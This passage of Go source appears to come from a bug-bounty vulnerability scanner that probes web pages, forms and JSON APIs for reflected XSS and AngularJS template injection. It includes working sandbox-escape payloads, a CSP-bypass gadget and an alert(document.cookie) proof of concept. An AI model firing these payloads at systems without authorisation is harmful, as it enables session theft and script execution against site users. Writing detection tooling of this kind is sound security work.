// exactly like a real browser's parser.
//
// An UNQUOTED attribute value is just as inert: per HTML5 parsing, it's
// terminated by the first unescaped whitespace or ">", so idx landing
// right after "attrname=" (with or without intervening whitespace, and
// no quote) means the marker's own trailing ">" would close BOTH the
// attribute value and the enclosing tag in one step -- no new element
// is ever created. Found live as a real false-positive gap: a template
// using unquoted attributes (legacy/ASP-classic-style markup) that
// HTML-escapes nothing would otherwise leave the tag reflecting
// verbatim inside one and get misread as a genuine new element.
func insideAttributeValue(body string, idx int) bool {
	ltIdx := strings.LastIndexByte(body[:idx], '<')
	if ltIdx == -1 {
		return false
	}
	const (
		stateOutside = iota
		stateAfterEquals
		stateDoubleQuoted
		stateSingleQuoted
		stateUnquoted
	)
	state := stateOutside
	for i := ltIdx + 1; i < idx; i++ {
		c := body[i]
		switch state {
		case stateOutside:
			switch c {
			case '=':
				state = stateAfterEquals
			case '>':
				// The tag's own real closing bracket, reached OUTSIDE
				// any open quote -- everything from here on belongs to
				// a different tag/plain text, never this tag's own
				// attribute values.
				return false
			}
		case stateAfterEquals:
			switch {
			case c == '"':
				state = stateDoubleQuoted
			case c == '\'':
				state = stateSingleQuoted
			case c == ' ' || c == '\t' || c == '\n' || c == '\r':
				// Whitespace between "=" and the value itself -- HTML5
				// skips it and stays in this state; the next non-
				// whitespace character (or idx itself) starts the value.
			default:
				state = stateUnquoted
			}
		case stateDoubleQuoted:
			if c == '"' {
				state = stateOutside
			}
		case stateSingleQuoted:
			if c == '\'' {
				state = stateOutside
			}
		case stateUnquoted:
			switch c {
			case ' ', '\t', '\n', '\r', '>':
				state = stateOutside
			}
		}
	}
	// Reaching idx while stateAfterEquals means idx is exactly where an
	// unquoted value would start (the payload's own first byte, never a
	// quote character for this package's own bare-tag payloads) -- same
	// "inside" conclusion as stateUnquoted itself.
	return state == stateDoubleQuoted || state == stateSingleQuoted || state == stateUnquoted || state == stateAfterEquals
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
}

func fetch(ctx context.Context, client *http.Client, method, targetURL string, body io.Reader, contentType string) (respBody, respContentType, rawReq string, err error) {
	req, err := http.NewRequestWithContext(ctx, method, targetURL, body)
	if err != nil {
		return "", "", "", err
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	resp, err := client.Do(req)
	if err != nil {
		return "", "", "", err
	}
	defer resp.Body.Close()
	raw, err := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	if err != nil {
		return "", "", "", err
	}
	return string(raw), resp.Header.Get("Content-Type"), rawreq.Capture(req), nil
}

// Test tries every query-string parameter on pageURL and every non-
// hidden, non-button, non-file field in body's forms for reflected
// XSS, one field at a time. Bounded to maxParamsPerURL query params
// and maxFieldsPerForm fields per form to keep the request count
// reasonable. verifier (nil-safe -- see xssverify.Verifier's own
// doc comment) re-checks every heuristically-confirmed candidate with
// a real headless browser before deciding severity/Exploited; see
// severityForExecution's doc comment.
//
// client is the caller's own HTTP client -- for an authenticated page
// this MUST be the host's authenticated session client (the same
// formClient every other per-page module in scan.go's vuln loop
// already receives, e.g. cmdinjection.Test/ssrf.Test), not a fresh
// anonymous one. Same bug shape as blindsqli.Test's own 2026-09-24
// fix: this package used to always build its own brand-new, cookie-
// less client internally, so every probe sent to an authenticated page
// landed on the same login-redirect response regardless of the
// payload -- a genuinely reflected/executable XSS behind a login wall
// could never be confirmed this way.
// onFinding, if non-nil, is called the INSTANT each Finding is
// confirmed -- in addition to it still being included in the returned
// slice -- so a caller can persist/report it right away instead of
// waiting for every remaining check (path segments, every form's own
// field battery, three separate AngularJS CSTI passes, dangling-
// markup's own OOB wait) to finish first. Found live (2026-09-30, the
// same live incident already fixed this way in cmdinjection.Test):
// without this, an already-confirmed Critical finding from the very
// FIRST query parameter tested sits completely invisible -- not
// returned, not persisted, not shown anywhere -- for however long
// every remaining, unrelated check this function still runs takes,
// which on a page with several forms and AngularJS in play can
// legitimately be minutes. Not target-specific: any page slow enough
// per-check (a real network round trip per headless-browser
// verification, several of them per remaining variant/form) hides an
// already-proven, serious finding behind however long the REST of
// Test happens to take.
func Test(ctx context.Context, client *http.Client, pageURL, body string, verifier *xssverify.Verifier, confirmer oob.Confirmer, onAttempt func(string), onFinding func(Finding)) []Finding {
	var out []Finding
	out = append(out, testQueryParams(ctx, client, pageURL, verifier, onAttempt, onFinding)...)
	out = append(out, testPathSegments(ctx, client, pageURL, verifier, onAttempt, onFinding)...)
	for _, form := range htmlform.Parse(body) {
		out = append(out, testForm(ctx, client, pageURL, form, verifier, onAttempt, onFinding)...)
		out = append(out, testAngularCSTIForm(ctx, client, pageURL, form, verifier, onAttempt, onFinding)...)
	}
	out = append(out, testAngularCSTI(ctx, client, pageURL, verifier, onAttempt, onFinding)...)
	out = append(out, testAngularCSTIHash(ctx, client, pageURL, verifier, onAttempt, onFinding)...)
	out = append(out, testAngularCSTINoStrings(ctx, client, pageURL, verifier, onAttempt, onFinding)...)
	out = append(out, testDanglingMarkup(ctx, client, pageURL, verifier, confirmer, onAttempt, onFinding)...)
	return out
}

// TestAPIEndpoint tries every query-string parameter AND every JSON
// request-body field apischema documented for ONE OpenAPI/Swagger/
// Postman-discovered API endpoint for reflected XSS -- the same static
// reflection heuristics (payloadVariants' own confirm() functions)
// testQueryParams/testForm already use, reaching a real PUT/PATCH (or
// a POST carrying a raw JSON body instead of a form-urlencoded one)
// endpoint's own body fields, a class of injection point Test can
// never see at all: an HTML <form> element has no markup for
// "submit this as PUT" or "submit this as JSON" -- see
// blindsqli.TestAPIEndpoint's own doc comment (same 2026-09-25 gap,
// same fix, mirrored into this package) for the live incident that
// surfaced this.
//
// Unlike Test's own field/query-param checks, this never attempts real
// headless-browser execution verification -- there is no page a
// browser could "navigate to" for a raw JSON API response (only an
// actual browser page render ever executes injected script; a fetch/
// XHR response body never does, no matter what it contains), so every
// match here is reported at the same honest "unescaped in an
// HTML-typed response, NOT independently confirmed to execute"
// confidence level Test itself already falls back to whenever real
// verification isn't available -- see severityForExecution/
// executionNote's own doc comments. A variant whose requireExecProof
// is set (the JS-context variants -- see payloadVariant's own doc
// comment on why those need it) can therefore never produce a finding
// here at all, exactly as if Test had been called with a nil verifier.
func TestAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, onAttempt func(string)) []Finding {
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method == "" || method == http.MethodGet {
		// A GET-method documented endpoint's query params are already
		// reached by Test via apischema.FuzzableURLs feeding this same
		// URL back into the normal crawl-and-test loop as an ordinary
		// page -- see blindsqli.TestAPIEndpoint's identical skip.
		return nil
	}

	// BaselineParams resolves ep's real captured example values (when
	// this Endpoint came from authcrawl's own passively-captured
	// browser traffic -- see apischema.FromRequest) in preference to
	// the hardcoded "1"/"test" placeholder below, and excludes a
	// credential-shaped field (the logged-in account's own email/
	// password) from ever being chosen as the injection TARGET.
	queryNames, bodyNames, baselineQuery, baselineBody := apischema.BaselineParams(ep)
	if len(queryNames) > maxParamsPerURL {
		queryNames = queryNames[:maxParamsPerURL]
	}
	if len(bodyNames) > maxFieldsPerForm {
		bodyNames = bodyNames[:maxFieldsPerForm]
	}
	if len(queryNames) == 0 && len(bodyNames) == 0 {
		return nil
	}

	send := func(kind, name, payload string) (respBody, contentType, raw string, err error) {
		u, perr := url.Parse(fullURL)
		if perr != nil {
			return "", "", "", perr
		}
		if len(baselineQuery) > 0 {
			vals := url.Values{}
			for k, v := range baselineQuery {
				vals.Set(k, v)
			}
			if kind == "query" {
				vals.Set(name, payload)
			}
			u.RawQuery = vals.Encode()
		}
		var bodyReader io.Reader
		if len(baselineBody) > 0 {
			fields := make(map[string]string, len(baselineBody))
			for k, v := range baselineBody {
				fields[k] = v
			}
			if kind == "body" {
				fields[name] = payload
			}
			raw2, jerr := json.Marshal(fields)
			if jerr != nil {
				return "", "", "", jerr
			}
			bodyReader = bytes.NewReader(raw2)
		}
		return fetch(ctx, client, method, u.String(), bodyReader, "application/json")
	}

	testPoint := func(kind, name string) []Finding {
		var out []Finding
		var pending *Finding
		for _, variant := range payloadVariants {
			if ctx.Err() != nil {
				break
			}
			marker := randomMarker()
			payload := variant.build(marker)
			if onAttempt != nil {
				onAttempt(fmt.Sprintf("trying reflected-XSS payload (%s) in JSON %s %s (method %s) at %s", variant.name, kind, name, method, fullURL))
			}
			respBody, contentType, raw, ferr := send(kind, name, payload)
			if ferr != nil {
				continue
			}
			if !variant.confirm(respBody, contentType, payload) || variant.requireExecProof {
				continue
			}
			severity, exploited := severityForExecution(false)
			f := Finding{
				// This path has no verifier and no navigable page to replay
				// against (a raw JSON API response body is never executed by
				// a browser -- see this function's own doc comment), so
				// execution is never OBSERVED here: the title must stay
				// honestly "unconfirmed", never "confirmed".
				Title:    reflectedTitle(false, "JSON "+kind+" "+name),
				Severity: severity, Exploited: exploited,
				Description: fmt.Sprintf("Submitting %s=%s as a JSON %s (method %s) to %s returned that exact tag verbatim, unescaped, "+
					"in the HTML response (%s) -- the server reflects this field into the page without HTML-escaping it.%s",
					name, payload, kind, method, fullURL, variant.name, executionNote(false)),
				Evidence: name + "=" + payload,
				URL:      fullURL, RawRequest: raw,
			}
			if pending == nil {
				pending = &f
			}
		}
		if pending != nil {
			out = append(out, *pending)
		}
		return out
	}

	var out []Finding
	for _, name := range queryNames {
		if ctx.Err() != nil {
			break
		}
		out = append(out, testPoint("query", name)...)
	}
	for _, name := range bodyNames {
		if ctx.Err() != nil {
			break
		}
		out = append(out, testPoint("body", name)...)
	}
	return out
}

// angularCSTIMathProbe is a harmless math expression used purely to
// DETECT whether a value is being evaluated as a live AngularJS
// template expression at all, before ever attempting a real sandbox-
// escape payload -- the same "cheap, safe detection probe before a
// real exploit attempt" discipline this project already applies
// elsewhere. {{7*7}} rendering as the real, COMPUTED text "49" is
// unambiguous, standard proof of client-side template injection --
// AngularJS's own {{...}} interpolation syntax evaluates it as a live
// expression, and a literal "{{7*7}}" string sitting unevaluated could
// never coincidentally become "49" any other way FROM THIS PROBE -- but
// "49" itself is an ordinary, short numeric string that a page's own,
// completely unrelated content can already contain (a price, a count, a
// date fragment) regardless of what this parameter holds. testAngularCSTI
// therefore always re-checks a harmless, non-numeric baseline rendering
// of the SAME page before ever trusting a "49" match as proof -- see its
// own doc comment.
const angularCSTIMathProbe = "{{7*7}}"

// angularCSTIMathProbeRaw is angularCSTIMathProbe's un-braced sibling,
// for testAngularCSTINoStrings' query-parameter-NAME channel: $parse(name)
// evaluates name directly AS an expression -- it is never compiled via
// {{...}} interpolation first, so wrapping it in braces there would just
// make $parse choke on literal "{" characters instead of evaluating a
// math expression at all.
const angularCSTIMathProbeRaw = "7*7"
const angularCSTIMathResult = "49"

// angularAppRe matches the two most common ways a page signals it's
// running AngularJS at all: the ng-app directive (bootstraps the
// framework on that element) or a direct reference to the angular.js
// script itself -- checked BEFORE ever trying a CSTI probe so this
// never wastes a real browser navigation on the overwhelming majority
// of pages that aren't running AngularJS at all.
var angularAppRe = regexp.MustCompile(`(?i)\bng-app\b|angular(?:\.min)?\.js`)

// angularCSTIExecPayload embeds ExecutionScriptJS(token) as the STRING
// argument to AngularJS's own well-documented sandbox-escape gadget --
// constructor.constructor(code)() constructs and immediately calls a
// new Function from an arbitrary code string, the standard, generally-
// applicable AngularJS CSTI-to-RCE technique (works against AngularJS
// 1.x versions whose expression sandbox this gadget defeats; AngularJS
// 1.6+ removed the expression sandbox entirely, at which point even a
// bare {{...}} expression already runs arbitrary code with no gadget
// needed at all). token must be the same one passed to the
// corresponding ConfirmGET call.
func angularCSTIExecPayload(token string) string {
	return `{{constructor.constructor('` + xssverify.ExecutionScriptJS(token) + `')()}}`
}

// angularCSTIHumanAlertPayload is angularCSTIExecPayload's human-facing
// sibling: the same constructor.constructor(...) sandbox-escape gadget,
// but with a real alert(document.cookie) call in place of bbtool's own
// internal, invisible ExecutionScriptJS flag -- see
// reflectedxss.humanAlertPayload's own doc comment for why bbtool's
// automated verification never uses a real alert() itself, but a human
// manually pasting this into their OWN browser needs to see one
// genuinely fire.
func angularCSTIHumanAlertPayload() string {
	return `{{constructor.constructor('alert(document.cookie)')()}}`
}

// angularCSPPrototypeMutationFlagName derives a bare-identifier-safe
// flag name from token, reusing the exact same identifierSafe-shaped
// convention xssverify.ExecutionScriptJS's own flag name follows (a
// plain property name here needs no "window." prefix or quoting at
// all, since it's set directly as [].constructor.prototype.<name>).
func angularCSPPrototypeMutationFlagName(token string) string {
	return "__bbtool_xss_confirmed_" + token + "__"
}

// angularCSPPrototypeMutationExecPayload is angularCSTIExecPayload's
// CSP-safe sibling, covering PortSwigger Web Security Academy's
// "Reflected XSS with AngularJS sandbox escape and CSP" lab: see
// xssverify.Verifier.ConfirmGlobalPrototypeMutation's own doc comment
// for the full explanation (verified live, 2026-09-25, by reading
// AngularJS 1.4.4's actual source) of why constructor.constructor(...)
// -- which needs Function-constructor-based code generation -- gets
// blocked by a real CSP header here, and why alert/window/eval are ALL
// permanently unreachable in this mode regardless of any sandbox
// bypass, leaving a plain property assignment on a built-in prototype
// as the only real, observable execution proof available.
func angularCSPPrototypeMutationExecPayload(token string) string {
	return "{{[].constructor.prototype." + angularCSPPrototypeMutationFlagName(token) + "=true}}"
}

// testAngularCSTI covers PortSwigger Web Security Academy's "Reflected
// XSS with AngularJS sandbox escape" labs -- client-side template
// injection (CSTI), a fundamentally
// different mechanism from every other technique in this package: the
// vulnerable code path is AngularJS's OWN {{...}} expression evaluator
// treating a reflected value as a live template, not a missing/broken
// HTML-escape at all -- a page can (and, in every real CSTI case,
// DOES) correctly HTML-escape "<"/">"/quotes and still be fully
// exploitable, since {{...}} needs none of those characters at all.
// Every step needs a real browser (Angular's templating only ever runs
// client-side) -- there is no plain-HTTP static check possible here,
// unlike this package's tag-based variants.
//
// Before ever trusting a "49" match from the math probe as proof of
// live evaluation, this also re-renders the SAME page with a harmless,
// non-numeric placeholder in the exact same parameter (never {{7*7}}
// itself) and confirms "49" does NOT already appear there -- found live
// as a real false-positive risk: "49" is a short, ordinary numeric
// string a page's own unrelated content can already contain (a price,
// an item count, a date fragment) with zero connection to this probe at
// all. A candidate whose baseline ALREADY contains "49" is skipped
// entirely: there is no way to safely distinguish genuine live
// evaluation from coincidence there, so this deliberately reports
// nothing rather than risk a fabricated CSTI finding.
func testAngularCSTI(ctx context.Context, client *http.Client, pageURL string, verifier *xssverify.Verifier, onAttempt func(string), onFinding func(Finding)) []Finding {
	if verifier == nil {
		return nil
	}
	u, err := url.Parse(pageURL)
	if err != nil || u.RawQuery == "" {
		return nil
	}
	// Cheap static pre-filter -- skip the real-browser cost entirely
	// for the overwhelming majority of non-Angular pages.
	body, _, _, err := fetch(ctx, client, http.MethodGet, pageURL, nil, "")
	if err != nil || !angularAppRe.MatchString(body) {
		return nil
	}

	vals := u.Query()
	names := make([]string, 0, len(vals))
	for name := range vals {
		names = append(names, name)
	}
	if len(names) > maxParamsPerURL {
		names = names[:maxParamsPerURL]
	}

	for _, name := range names {
		if ctx.Err() != nil {
			return nil
		}
		probeVals := url.Values{}
		for k, v := range vals {
			probeVals[k] = v
		}
		probeVals.Set(name, angularCSTIMathProbe)
		probeURL := *u
		probeURL.RawQuery = probeVals.Encode()

		if onAttempt != nil {
			onAttempt("trying AngularJS client-side template injection probe in query param " + name + " at " + probeURL.String())
		}
		if !verifier.ConfirmTextRendered(ctx, probeURL.String(), angularCSTIMathResult) {
			continue
		}

		// Guard against a false CSTI claim from a page that already,
		// coincidentally, renders "49" somewhere unrelated to this
		// parameter at all -- re-render the SAME page with a harmless,
		// non-numeric placeholder in this exact parameter (never the
		// {{7*7}} probe) and confirm "49" does NOT already appear there
		// before ever trusting the probe's own match above as proof of
		// live template evaluation. See this function's own doc comment.
		baselineVals := url.Values{}
		for k, v := range vals {
			baselineVals[k] = v
		}
		baselineVals.Set(name, "bbtoolcstibaseline"+randomMarker())
		baselineURL := *u
		baselineURL.RawQuery = baselineVals.Encode()
		if onAttempt != nil {
			onAttempt("checking baseline rendering (harmless placeholder, no CSTI probe) for query param " + name + " before trusting the math-probe match")
		}
		if verifier.ConfirmTextRendered(ctx, baselineURL.String(), angularCSTIMathResult) {
			// "49" is already present in this page's rendered text
			// regardless of what this parameter holds -- can never
			// safely distinguish live evaluation from coincidence here.
			continue
		}

		// Confirmed this param is live-evaluated as an Angular template
		// expression -- escalate to the real sandbox-escape gadget.
		token := xssverify.NewToken()
		execVals := url.Values{}
		for k, v := range vals {
			execVals[k] = v
		}
		execVals.Set(name, angularCSTIExecPayload(token))
		execURL := *u
		execURL.RawQuery = execVals.Encode()
		if onAttempt != nil {
			onAttempt("confirmed CSTI in query param " + name + " -- re-verifying full sandbox-escape execution at " + execURL.String())
		}
		confirmedExec, screenshot := verifier.ConfirmGET(ctx, execURL.String(), token)

		// The constructor.constructor(...) gadget above needs Function-
		// constructor-based code generation, which a real CSP header
		// blocks outright -- PortSwigger Web Security Academy's own
		// "Reflected XSS with AngularJS sandbox escape and CSP" lab is
		// exactly this shape. Before giving up to the degraded "CSTI
		// proven, not exploited" report below, try the CSP-safe
		// prototype-mutation gadget instead: no window/alert/eval
		// reference anywhere, so a strict script-src CSP can't block it,
		// and AngularJS's own ensureSafeObject check doesn't reject it
		// either (see ConfirmGlobalPrototypeMutation's own doc comment).
		var cspSafeExec bool
		if !confirmedExec {
			cspToken := xssverify.NewToken()
			cspExecVals := url.Values{}
			for k, v := range vals {
				cspExecVals[k] = v
			}
			cspExecVals.Set(name, angularCSPPrototypeMutationExecPayload(cspToken))
			cspExecURL := *u
			cspExecURL.RawQuery = cspExecVals.Encode()
			if onAttempt != nil {
				onAttempt("first sandbox-escape gadget did not confirm (likely CSP-blocked) -- trying the CSP-safe prototype-mutation gadget at " + cspExecURL.String())
			}
			if verifier.ConfirmGlobalPrototypeMutation(ctx, cspExecURL.String(), angularCSPPrototypeMutationFlagName(cspToken)) {
				cspSafeExec = true
				execURL = cspExecURL
			}
		}

		severity, exploited, execNote := SeverityMedium, false, ""
		if confirmedExec {
			severity, exploited = SeverityCritical, true
			pocVals := url.Values{}
			for k, v := range vals {
				pocVals[k] = v
			}
			pocVals.Set(name, angularCSTIHumanAlertPayload())
			pocURL := *u
			pocURL.RawQuery = pocVals.Encode()
			execNote = " Independently re-verified: AngularJS's own constructor.constructor(...) sandbox-escape gadget " +
				"actually EXECUTED arbitrary JavaScript (confirmed via real DOM/window state) -- this is a fully proven, " +
				"real exploit. Manual PoC (paste into your own browser -- a real alert() popup confirms it): " + pocURL.String()
		} else if cspSafeExec {
			severity, exploited = SeverityCritical, true
			execNote = " Independently re-verified: the CSP-safe prototype-mutation gadget (no window/alert/eval " +
				"reference at all) actually EXECUTED arbitrary JavaScript (confirmed via real global state mutation) " +
				"-- this is a fully proven, real exploit that works even against a strict Content-Security-Policy " +
				"blocking Function-constructor-based code generation."
		} else {
			execNote = fmt.Sprintf(" The %s math probe confirmed this value IS live-evaluated as an AngularJS template "+
				"expression (rendered as %q, not left as literal text) -- proof of client-side template injection. "+
				"Neither sandbox-escape gadget tried here independently confirmed full code execution (a different "+
				"AngularJS version or a patched sandbox are common reasons) -- but CSTI itself is already proven; "+
				"manual follow-up with a version-specific gadget is recommended.", angularCSTIMathProbe, angularCSTIMathResult)
		}

		f := Finding{
			Title:    "Client-Side Template Injection (AngularJS) confirmed via query parameter " + name,
			Severity: severity, Exploited: exploited,
			Description: fmt.Sprintf("Submitting %s=%s to %s and loading it in a real browser rendered the literal text "+
				"%q as the COMPUTED value %q -- this page runs AngularJS and evaluates this parameter as a live "+
				"{{...}} template expression, not static text. This is a fundamentally different bug from a missing "+
				"HTML-escape: correctly escaping \"<\"/\">\"/quotes does nothing here, since %q needs none of them.%s",
				name, angularCSTIMathProbe, pageURL, angularCSTIMathProbe, angularCSTIMathResult, angularCSTIMathProbe, execNote),
			Evidence:   fmt.Sprintf("%s=%s rendered as visible page text %q", name, angularCSTIMathProbe, angularCSTIMathResult),
			URL:        execURL.String(),
			Screenshot: screenshot,
		}
		if onFinding != nil {
			onFinding(f)
		}
		return []Finding{f}
	}
	return nil
}

// testAngularCSTIForm is testAngularCSTI's FORM-delivered sibling: the
// query-parameter path above can only ever test a parameter the CRAWLED
// URL already carries in its own query string (u.RawQuery == "" bails
// out immediately) -- a GET-method <form> whose own action carries no
// query string at all until a real submission adds one (a search box
// being the textbook case: the crawled link is bare "/", the "search"
// field only ever becomes "?search=..." once someone actually submits
// it) is invisible to it entirely, exactly the same field-vs-query-
// param split this package's own testQueryParams/testForm already have
// for the tag-based techniques. Found live (2026-09-27) against
// PortSwigger Web Security Academy's "DOM XSS in AngularJS expression
// with angle brackets and double quotes HTML-encoded" lab: its search
// form's action page carries no query string of its own, so
// testAngularCSTI's own precondition made it bail out before even
// fetching the page to check for AngularJS at all.
func testAngularCSTIForm(ctx context.Context, client *http.Client, pageURL string, form htmlform.Form, verifier *xssverify.Verifier, onAttempt func(string), onFinding func(Finding)) []Finding {
	if verifier == nil {
		return nil
	}
	actionURL, err := form.ResolveAction(pageURL)
	if err != nil {
		actionURL = pageURL
	}
	method := strings.ToUpper(strings.TrimSpace(form.Method))
	if method == "" {
		method = http.MethodPost
	}

	// Cheap static pre-filter -- skip the real-browser cost entirely for
	// the overwhelming majority of non-Angular pages. Checked against
	// pageURL (the page the form itself sits on), not actionURL: the
	// ng-app bootstrap attribute lives on that page's own <html>/<body>,
	// which is what actually compiles the SUBMISSION RESPONSE's DOM too
	// whenever action targets the same Angular-bootstrapped app (the
	// common case for a same-page search form).
	body, _, _, err := fetch(ctx, client, http.MethodGet, pageURL, nil, "")
	if err != nil || !angularAppRe.MatchString(body) {
		return nil
	}

	var testableFields []string
	baseline := map[string]string{}
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "file" {
			continue
		}
		// See testForm's own identical guard/doc comment: a credential
		// field never becomes the injection target and never gets a
		// synthetic bystander value -- whatever it already held is
		// submitted unchanged.
		if in.IsCredentialField() {
			baseline[in.Name] = in.Value
			continue
		}
		baseline[in.Name] = in.SyntheticValue()
		if in.Type != "hidden" {
			testableFields = append(testableFields, in.Name)
		}
	}
	// See htmlform.Form.SubmitFieldValue's own doc comment: a form gated
	// behind a named submit button never runs its handler at all
	// without this.
	if name, value, ok := form.SubmitFieldValue(); ok {
		baseline[name] = value
	}
	if len(testableFields) > maxFieldsPerForm {
		testableFields = testableFields[:maxFieldsPerForm]
	}

	for _, field := range testableFields {
		if ctx.Err() != nil {
			return nil
		}
		probeFields := map[string]string{}
		for k, v := range baseline {
			probeFields[k] = v
		}
		probeFields[field] = angularCSTIMathProbe

		if onAttempt != nil {
			onAttempt("trying AngularJS client-side template injection probe in field " + field + " at " + actionURL)
		}
		if !verifier.ConfirmTextRenderedFormSubmit(ctx, actionURL, method, probeFields, angularCSTIMathResult) {
			continue
		}

		// Same false-positive guard testAngularCSTI applies -- see its
		// own doc comment: re-submit with a harmless, non-numeric
		// placeholder in this exact field and confirm "49" does NOT
		// already appear before trusting the probe's own match above.
		baselineFields := map[string]string{}
		for k, v := range baseline {
			baselineFields[k] = v
		}
		baselineFields[field] = "bbtoolcstibaseline" + randomMarker()
		if onAttempt != nil {
			onAttempt("checking baseline rendering (harmless placeholder, no CSTI probe) for field " + field + " before trusting the math-probe match")
		}
		if verifier.ConfirmTextRenderedFormSubmit(ctx, actionURL, method, baselineFields, angularCSTIMathResult) {
			continue
		}

		// Confirmed this field is live-evaluated as an Angular template
		// expression -- escalate to the real sandbox-escape gadget.
		token := xssverify.NewToken()
		execFields := map[string]string{}
		for k, v := range baseline {
			execFields[k] = v
		}
		execFields[field] = angularCSTIExecPayload(token)
		if onAttempt != nil {
			onAttempt("confirmed CSTI in field " + field + " -- re-verifying full sandbox-escape execution at " + actionURL)
		}
		confirmedExec, screenshot := verifier.ConfirmFormSubmit(ctx, actionURL, method, execFields, token)

		// Same CSP-safe fallback testAngularCSTI applies -- see its own
		// doc comment.
		var cspSafeExec bool
		if !confirmedExec {
			cspToken := xssverify.NewToken()
			cspExecFields := map[string]string{}
			for k, v := range baseline {
				cspExecFields[k] = v
			}
			cspExecFields[field] = angularCSPPrototypeMutationExecPayload(cspToken)
			if onAttempt != nil {
				onAttempt("first sandbox-escape gadget did not confirm (likely CSP-blocked) -- trying the CSP-safe prototype-mutation gadget in field " + field)
			}
			if verifier.ConfirmGlobalPrototypeMutationFormSubmit(ctx, actionURL, method, cspExecFields, angularCSPPrototypeMutationFlagName(cspToken)) {
				cspSafeExec = true
			}
		}

		severity, exploited, execNote := SeverityMedium, false, ""
		if confirmedExec {
			severity, exploited = SeverityCritical, true
			execNote = " Independently re-verified: AngularJS's own constructor.constructor(...) sandbox-escape gadget " +
				"actually EXECUTED arbitrary JavaScript (confirmed via real DOM/window state) -- this is a fully proven, " +
				"real exploit. Manual PoC (submit this form with " + field + " set to " + angularCSTIHumanAlertPayload() +
				" -- a real alert() popup confirms it)."
		} else if cspSafeExec {
			severity, exploited = SeverityCritical, true
			execNote = " Independently re-verified: the CSP-safe prototype-mutation gadget (no window/alert/eval " +
				"reference at all) actually EXECUTED arbitrary JavaScript (confirmed via real global state mutation) " +
				"-- this is a fully proven, real exploit that works even against a strict Content-Security-Policy " +
				"blocking Function-constructor-based code generation."
		} else {
			execNote = fmt.Sprintf(" The %s math probe confirmed this value IS live-evaluated as an AngularJS template "+
				"expression (rendered as %q, not left as literal text) -- proof of client-side template injection. "+
				"Neither sandbox-escape gadget tried here independently confirmed full code execution (a different "+
				"AngularJS version or a patched sandbox are common reasons) -- but CSTI itself is already proven; "+
				"manual follow-up with a version-specific gadget is recommended.", angularCSTIMathProbe, angularCSTIMathResult)
		}

		f := Finding{
			Title:    "Client-Side Template Injection (AngularJS) confirmed via field " + field,
			Severity: severity, Exploited: exploited,
			Description: fmt.Sprintf("Submitting %s=%s to %s (a form field, not an existing URL query parameter) and "+
				"loading the response in a real browser rendered the literal text %q as the COMPUTED value %q -- this "+
				"page runs AngularJS and evaluates this field as a live {{...}} template expression, not static text. "+
				"This is a fundamentally different bug from a missing HTML-escape: correctly escaping \"<\"/\">\"/quotes "+
				"does nothing here, since %q needs none of them.%s",
				field, angularCSTIMathProbe, actionURL, angularCSTIMathProbe, angularCSTIMathResult, angularCSTIMathProbe, execNote),
			Evidence:   fmt.Sprintf("%s=%s rendered as visible page text %q", field, angularCSTIMathProbe, angularCSTIMathResult),
			URL:        actionURL,
			Screenshot: screenshot,
		}
		if onFinding != nil {
			onFinding(f)
		}
		return []Finding{f}
	}
	return nil
}

// testAngularCSTIHash is testAngularCSTI's location.hash-sourced
// sibling, covering PortSwigger Web Security Academy's "DOM XSS in
// AngularJS expression" lab: a value read CLIENT-SIDE from
// location.hash -- never sent to the server at all -- that an
// AngularJS-bootstrapped page then compiles/evaluates as a live
// {{...}} template expression. testAngularCSTI's own query-string path
// can only ever catch a server-round-trip variant of this bug; a pure
// DOM source needs a real browser navigating to a URL with the probe
// already in the fragment (domxss.TestLocationHash's own approach for
// its bare-tag sinks), just checking for the Angular math-probe/gadget
// instead. Reuses xssverify.Verifier.ConfirmTextRendered/ConfirmGET
// as-is: both already do a plain page.Navigate(targetURL), which sets
// location.hash correctly on a fresh page load with no extra JS-side
// hash-setting step needed.
func testAngularCSTIHash(ctx context.Context, client *http.Client, pageURL string, verifier *xssverify.Verifier, onAttempt func(string), onFinding func(Finding)) []Finding {
	if verifier == nil {
		return nil
	}
	// Same cheap static pre-filter as testAngularCSTI: a hash value is
	// never sent to the server, but ng-app/angular.js itself IS part of
	// the page's own static markup, so a plain HTTP fetch still works
	// here to skip the real-browser cost for non-Angular pages.
	body, _, _, err := fetch(ctx, client, http.MethodGet, pageURL, nil, "")
	if err != nil || !angularAppRe.MatchString(body) {
		return nil
	}
	base, err := url.Parse(pageURL)
	if err != nil {
		return nil
	}

	probeURL := *base
	probeURL.Fragment = angularCSTIMathProbe
	if onAttempt != nil {
		onAttempt("trying AngularJS client-side template injection probe in location.hash at " + probeURL.String())
	}
	if !verifier.ConfirmTextRendered(ctx, probeURL.String(), angularCSTIMathResult) {
		return nil
	}

	// Same false-positive guard testAngularCSTI applies -- see its own
	// doc comment: re-render with a harmless, non-numeric hash value and
	// confirm "49" does NOT already appear before trusting the probe.
	baselineURL := *base
	baselineURL.Fragment = "bbtoolcstibaseline" + randomMarker()
	if onAttempt != nil {
		onAttempt("checking baseline rendering (harmless placeholder, no CSTI probe) for location.hash before trusting the math-probe match")
	}
	if verifier.ConfirmTextRendered(ctx, baselineURL.String(), angularCSTIMathResult) {
		return nil
	}

	token := xssverify.NewToken()
	execURL := *base
	execURL.Fragment = angularCSTIExecPayload(token)
	if onAttempt != nil {
		onAttempt("confirmed CSTI in location.hash -- re-verifying full sandbox-escape execution at " + execURL.String())
	}
	confirmedExec, screenshot := verifier.ConfirmGET(ctx, execURL.String(), token)

	severity, exploited, execNote := SeverityMedium, false, ""
	if confirmedExec {
		severity, exploited = SeverityCritical, true
		pocURL := *base
		pocURL.Fragment = angularCSTIHumanAlertPayload()
		execNote = " Independently re-verified: AngularJS's own constructor.constructor(...) sandbox-escape gadget " +
			"actually EXECUTED arbitrary JavaScript (confirmed via real DOM/window state) -- this is a fully proven, " +
			"real exploit. Manual PoC (paste into your own browser -- a real alert() popup confirms it): " + pocURL.String()
	} else {
